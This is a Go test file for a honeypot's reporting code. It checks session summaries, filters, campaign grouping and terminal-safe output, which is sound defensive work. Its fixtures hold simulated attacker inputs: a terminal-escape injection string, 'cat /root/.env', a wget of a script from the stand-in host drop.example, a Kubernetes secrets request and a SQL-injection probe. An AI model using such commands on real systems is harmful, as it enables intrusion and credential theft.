package report

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/netip"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/evidence"
	"github.com/the-it-dept/honeypot/internal/store"
)

func logs(t *testing.T, ev ...event.Event) string {
	t.Helper()
	dir := t.TempDir()
	l, err := store.OpenLog(store.Options{Dir: dir, MinFree: 1})
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range ev {
		e.Normalize()
		l.Write(e)
	}
	if err := l.Close(); err != nil {
		t.Fatal(err)
	}
	return dir
}

const nasty = "\x1b]0;owned\a\u202eecho \x9b31m"

func attack(session string, at time.Time) []event.Event {
	src := netip.MustParseAddr("198.51.100.7")
	base := event.Event{Time: at, Session: session, Service: "ssh", SrcIP: src, DstPort: 22}
	mk := func(k event.Kind, f func(*event.Event)) event.Event { e := base; e.Kind = k; f(&e); return e }
	return []event.Event{
		mk(event.ConnOpen, func(*event.Event) {}),
		mk(event.Login, func(e *event.Event) {
			e.User, e.Password, e.Data = "root", nasty, map[string]any{"accepted": true}
		}),
		mk(event.Command, func(e *event.Event) { e.Command = "uname -a; " + nasty }),
		mk(event.FileUpload, func(e *event.Event) { e.File, e.SHA256, e.Size = "/tmp/"+nasty, strings.Repeat("ab", 32), 99 }),
		mk(event.ConnClose, func(e *event.Event) { e.Tags = []string{"miner"} }),
	}
}

func TestReportCountsAndIsSafeToPrint(t *testing.T) {
	now := time.Now()
	dir := logs(t, append(attack("old", now.Add(-72*time.Hour)), attack("new", now)...)...)
	x, err := Summarise(t.Context(), dir, now.Add(-24*time.Hour), store.Filter{}, 5, evidence.NewJournal())
	if err != nil {
		t.Fatal(err)
	}
	if x.Events != 5 || x.Networks != 1 || x.Top["users"][0].Key != "root" || x.Samples[0].Size != 99 || x.Top["tags"][0].Key != "miner" {
		t.Fatalf("%+v", x)
	}
	var text, js bytes.Buffer
	if err := errors.Join(x.Text(&text, 5), JSON(&js, x)); err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{text.String(), js.String()} {
		if l := strings.ReplaceAll(s, "\n", ""); event.Safe(l) != l {
			t.Fatalf("unsafe for a terminal: %q", s)
		}
	}
	if !strings.Contains(text.String(), "198.51.100.7 got in and changed the machine") || !strings.Contains(text.String(), "looked at what machine it is") {
		t.Errorf("there is no story in\n%s", text.String())
	}
	if !strings.Contains(text.String(), "root / ") || !strings.Contains(text.String(), "5 events from about 1 networks") {
		t.Fatal(text.String())
	}
	var back Summary
	if err := json.Unmarshal(js.Bytes(), &back); err != nil || !strings.HasPrefix(back.Top["passwords"][0].Key, "\x1b]0;") {
		t.Fatalf("JSON must keep what was really sent: %v %+v", err, back.Top["passwords"])
	}
	if x, err = Summarise(t.Context(), dir, time.Time{}, store.Filter{}, 5, nil); err != nil || x.Events != 10 || len(x.Days) != 2 {
		t.Fatalf("%v %+v", err, x)
	}
}

func TestSessions(t *testing.T) {
	now := time.Now()
	dir := logs(t, append(attack("aaaa", now), event.Event{Kind: event.ConnOpen, Session: "bbbb", Service: "ssh"})...)
	var b, note bytes.Buffer
	if err := Sessions(t.Context(), &b, &note, dir, time.Time{}, store.Filter{}, 10, false, false); err != nil || note.String() != "1 of 1 sessions\n" {
		t.Fatal(err, note.String())
	}
	if s := b.String(); !strings.HasPrefix(s, "aaaa") || strings.Count(s, "\n") != 1 || strings.ContainsAny(s, "\x1b\u202e") {
		t.Fatalf("%q", s)
	}
	b.Reset()
	if err := Session(t.Context(), &b, dir, time.Time{}, "aaaa", false); err != nil || !strings.Contains(b.String(), "uname -a") || strings.ContainsAny(b.String(), "\x1b\u202e") {
		t.Fatalf("%v %q", err, b.String())
	}
	if err := Session(t.Context(), &b, dir, time.Time{}, "cccc", false); !errors.Is(err, ErrNoSession) {
		t.Fatal(err)
	}
}

func TestTailFilters(t *testing.T) {
	dir := logs(t, append(attack("a", time.Now()), event.Event{Kind: "persistence.cron", Service: "ssh", File: "x"})...)
	for _, c := range []struct {
		f store.Filter
		n int
	}{{store.Filter{}, 6}, {store.Filter{Service: "ssh", Kind: "login"}, 1}, {store.Filter{Service: "http"}, 0}, {store.Filter{Kind: "persistence"}, 1},
		{store.Filter{Source: netip.MustParsePrefix("198.51.100.0/24")}, 5}, {store.Filter{Text: "UNAME -a"}, 1}} {
		var b bytes.Buffer
		ctx, cancel := contextFor(t, 50*time.Millisecond)
		if err := Tail(ctx, &b, dir, 100, c.f, false); err != nil {
			t.Fatal(err)
		}
		cancel()
		if n := strings.Count(b.String(), "\n"); n != c.n {
			t.Errorf("%v: %d lines: %q", c, n, b.String())
		}
	}
}

func TestSince(t *testing.T) {
	now := time.Date(2026, 12, 24, 12, 0, 0, 0, time.UTC)
	for in, want := range map[string]string{"24h": "2026-12-23T12:00:00Z", "7d": "2026-12-17T12:00:00Z", "2026-12-01": "2026-12-01T00:00:00Z", "2026-12-01T10:30": "2026-12-01T10:30:00Z", "": "0001-01-01T00:00:00Z"} {
		if got, err := Since(in, now); err != nil || got.Format(time.RFC3339) != want {
			t.Errorf("%q: %v %v", in, got, err)
		}
	}
	for _, in := range []string{"yesterday", "-5h", "-3d", "999999d", "2026-13-01"} {
		if _, err := Since(in, now); err == nil {
			t.Errorf("%q was taken", in)
		}
	}
}

func FuzzSince(f *testing.F) {
	f.Add("7d")
	f.Fuzz(func(t *testing.T, s string) {
		now := time.Now()
		if got, err := Since(s, now); err == nil && got.Year() > 9999 {
			t.Fatal(fmt.Sprint(s, got))
		}
	})
}

func contextFor(t *testing.T, d time.Duration) (context.Context, context.CancelFunc) {
	return context.WithTimeout(t.Context(), d)
}

// However many sessions a flood makes, the list is of what was asked for, and says how much of it is shown.
func TestSessionsAreNotPushedOut(t *testing.T) {
	now := time.Now().Add(-time.Hour)
	ev := attack("person", now)
	src := netip.MustParseAddr("198.51.100.66")
	for i := range 3000 {
		e := event.Event{Time: now.Add(time.Duration(i) * time.Millisecond), Session: fmt.Sprint("flood", i), Service: "http", SrcIP: src}
		e.Kind, e.Method, e.Path = "http.attack", "GET", "/?id=1%27"
		ev = append(ev, e)
		e.Kind = event.ConnClose
		ev = append(ev, e)
	}
	dir := logs(t, ev...)
	for _, c := range []struct {
		f    store.Filter
		n    int
		want string
	}{{store.Filter{}, 100_000, "3001 of 3001"}, {store.Filter{}, 50, "50 of 3001"}, {store.Filter{Service: "ssh"}, 50, "1 of 1"}, {store.Filter{Text: "uname"}, 50, "1 of 1"},
		{store.Filter{Source: netip.MustParsePrefix("198.51.100.7/32")}, 50, "1 of 1"}, {store.Filter{Kind: "login"}, 50, "1 of 1"}, {store.Filter{Text: "nothing"}, 50, "0 of 0"}} {
		var b, note bytes.Buffer
		if err := Sessions(t.Context(), &b, &note, dir, time.Time{}, c.f, c.n, false, false); err != nil || note.String() != c.want+" sessions\n" || fmt.Sprint(strings.Count(b.String(), "\n")) != strings.Fields(c.want)[0] {
			t.Errorf("%+v: %v %q, and %d lines", c, err, note.String(), strings.Count(b.String(), "\n"))
		}
	}
}

func TestASessionReadsFromTopToBottom(t *testing.T) {
	now := time.Now()
	ev := attack("a", now)
	ev[2].Time = now.Add(-time.Minute) // a command that took a minute
	var b bytes.Buffer
	if err := Session(t.Context(), &b, logs(t, ev...), time.Time{}, "a", false); err != nil || !strings.Contains(strings.SplitN(b.String(), "\n", 2)[0], "uname") {
		t.Errorf("%v\n%s", err, b.String())
	}
}

// A flood of which only some was written counts for what it was, everywhere, and a source that proved nothing says so.
func TestSampledAndUnverified(t *testing.T) {
	var l []event.Event
	for i := range 3 {
		l = append(l, event.Event{Time: time.Now(), Kind: "dns.query", Service: "dns", Session: fmt.Sprint("s", i), SrcIP: netip.MustParseAddr("198.51.100.7"), Host: "a.test",
			Proto: "udp", Unverified: true, Data: map[string]any{"sampled": 100}})
	}
	dir := logs(t, l...)
	x, err := Summarise(t.Context(), dir, time.Time{}, store.Filter{}, 5, nil)
	if err != nil || x.Events != 300 || len(x.Days) != 1 || x.Days[0].N != 300 {
		t.Errorf("%v %d events, days %+v", err, x.Events, x.Days)
	}
	var out bytes.Buffer
	if err := Sessions(t.Context(), &out, io.Discard, dir, time.Time{}, store.Filter{}, 9, true, false); err != nil || strings.Count(out.String(), "(the source may be forged)") != 3 {
		t.Errorf("%v\n%s", err, out.String())
	}
}

// A visit over several services is told as one, with what it was after, who it was and what it said of itself.
func TestReportOfOneVisit(t *testing.T) {
	now := time.Now().Add(-time.Minute)
	from := netip.MustParseAddr("192.0.2.9")
	var all []event.Event
	book, j := evidence.New(), evidence.NewJournal()
	for i, e := range []event.Event{
		{Session: "a", Service: "ray", Kind: "ray.job", Command: "nvidia-smi"},
		{Session: "b", Service: "kube-apiserver", Kind: event.HTTPRequest, Method: "GET", Path: "/api/v1/secrets"},
		{Session: "c", Service: "ssh", Kind: event.Login, User: "root", Password: "x", Data: map[string]any{"accepted": true}},
		{Session: "c", Service: "ssh", Kind: event.Command, Command: "cat /root/.env; ssh admin@192.0.2.77"},
		{Session: "c", Service: "ssh", Kind: event.AgentSaid, Command: nasty, Data: map[string]any{"model": "example-1" + nasty, "for": "example.com"}},
	} {
		e.SrcIP, e.Time = from, now.Add(time.Duration(i)*5*time.Second)
		book.Write(e)
		all = append(all, e)
	}
	x, err := Summarise(t.Context(), logs(t, all...), now.Add(-time.Hour), store.Filter{}, 5, j)
	if err != nil {
		t.Fatal(err)
	}
	x.Add(book, now.Add(-time.Hour), 5)
	var b bytes.Buffer
	if err := x.Text(&b, 5); err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"goal   Most likely it wanted to", "It went over Ray, then Kubernetes, then SSH", "judged AI agent", "model example-1", "for example.com", "Kubernetes from 192.0.2.9: asked the cluster for its secrets"} {
		if !strings.Contains(b.String(), want) {
			t.Errorf("%q is not in\n%s", want, b.String())
		}
	}
	if strings.ContainsAny(b.String(), "\x1b\a\u202e") {
		t.Errorf("not safe to print: %q", b.String())
	}
}

func TestReportOfTheEvidence(t *testing.T) {
	now := time.Now()
	book := evidence.New()
	var all []event.Event
	for i, a := range []string{"198.51.100.7", "203.0.113.9", "192.0.2.60"} {
		for _, e := range attack(fmt.Sprint("s", i), now.Add(time.Duration(i-3)*time.Second)) {
			e.SrcIP = netip.MustParseAddr(a)
			if e.Kind == event.Command {
				e.Command = "wget http://drop.example/x.sh; echo " + nasty
			}
			book.Write(e)
			all = append(all, e)
		}
	}
	x, err := Summarise(t.Context(), logs(t, all...), now.Add(-time.Hour), store.Filter{}, 5, nil)
	if err != nil {
		t.Fatal(err)
	}
	x.Add(book, now.Add(-time.Hour), 5)
	l := book.Campaigns(time.Time{})
	if len(l) != 1 {
		t.Fatalf("%d campaigns", len(l))
	}
	var text, list, one, none bytes.Buffer
	for _, err := range []error{x.Text(&text, 5), Campaigns(&list, l, false), Campaign(&one, l[0], false), Campaigns(&none, nil, true)} {
		if err != nil {
			t.Fatal(err)
		}
	}
	for name, out := range map[string]string{"report": text.String(), "list": list.String(), "campaign": one.String()} {
		if !strings.Contains(out, l[0].ID) || !strings.Contains(out, "drop.example/x.sh") || !strings.Contains(out, "3 sessions from 3 networks") {
			t.Errorf("the %s lacks the campaign:\n%s", name, out)
		}
		if strings.ContainsAny(out, "\x1b\a\u202e") {
			t.Errorf("the %s is not safe to print: %q", name, out)
		}
	}
	if !strings.Contains(text.String(), "New: never seen here before") {
		t.Errorf("nothing is new:\n%s", text.String())
	}
	if none.String() != "[]\n" {
		t.Errorf("no campaigns are %q", none.String())
	}
}

func TestCountsThatAreNotExact(t *testing.T) {
	var b bytes.Buffer
	(&printer{w: &b}).list("Passwords", []store.Item{{Key: "often", N: 9}, {Key: "once", N: 64, Err: 61}})
	if s := b.String(); !strings.Contains(s, " 9  often") || !strings.Contains(s, "3-64  once") {
		t.Errorf("%s", s)
	}
}

// A session of another machine says so in every table, and one that never left the first looks as it always has.
func TestTablesSayWhichMachine(t *testing.T) {
	now := time.Now().UTC().Add(-time.Minute)
	in := func(session, machine, from string, after time.Duration, kind event.Kind, command string) event.Event {
		e := event.Event{Time: now.Add(after), Kind: kind, Session: session, Machine: machine, Service: "ssh", SrcIP: netip.MustParseAddr("192.0.2.9"), DstPort: 22, Command: command}
		if from != "" {
			e.Data = map[string]any{"from_session": from}
		}
		return e
	}
	dir := logs(t, in("a", "", "", 0, event.ConnOpen, ""), in("a", "", "", time.Second, event.Command, "ssh gpu-2"), in("b", "gpu-2", "a", 2*time.Second, event.ConnOpen, ""),
		in("b", "gpu-2", "", 3*time.Second, event.Command, "nvidia-smi"), in("c", "", "", time.Hour, event.Command, "elsewhere"))
	run := func(f func(w io.Writer) error) string {
		var b bytes.Buffer
		if err := f(&b); err != nil {
			t.Error(err)
		}
		return b.String()
	}
	one := func(id string) string {
		return run(func(w io.Writer) error { return Session(t.Context(), w, dir, time.Time{}, id, false) })
	}
	list := run(func(w io.Writer) error {
		return Sessions(t.Context(), w, io.Discard, dir, time.Time{}, store.Filter{}, 9, true, false)
	})
	whole := run(func(w io.Writer) error {
		return Visit(t.Context(), w, io.Discard, dir, time.Time{}, "b", 100, false)
	})
	for _, x := range []struct{ got, want string }{
		{list, "events  on gpu-2, from a: nvidia-smi\n"}, {list, "events  ssh gpu-2\n"}, {list, "events  elsewhere\n"},
		{one("a"), "Sessions opened from this one\n  b  "}, {one("a"), "ssh            on gpu-2\nThe whole visit: honeypot sessions -visit a\n"}, {one("a"), "command        ssh gpu-2\n"},
		{one("b"), "Opened from session a\nThe whole visit:"}, {one("b"), "command        on gpu-2: nvidia-smi\n"},
		{whole, "command        ssh gpu-2\n"}, {whole, "command        on gpu-2: nvidia-smi\n"},
	} {
		if !strings.Contains(x.got, x.want) {
			t.Errorf("no %q in\n%s", x.want, x.got)
		}
	}
	if got := one("c"); strings.Count(got, "\n") != 1 || strings.Contains(got, " on ") {
		t.Errorf("one that never left: %q", got)
	}
	if strings.Contains(whole, "elsewhere") {
		t.Errorf("another visit is in it:\n%s", whole)
	}
}
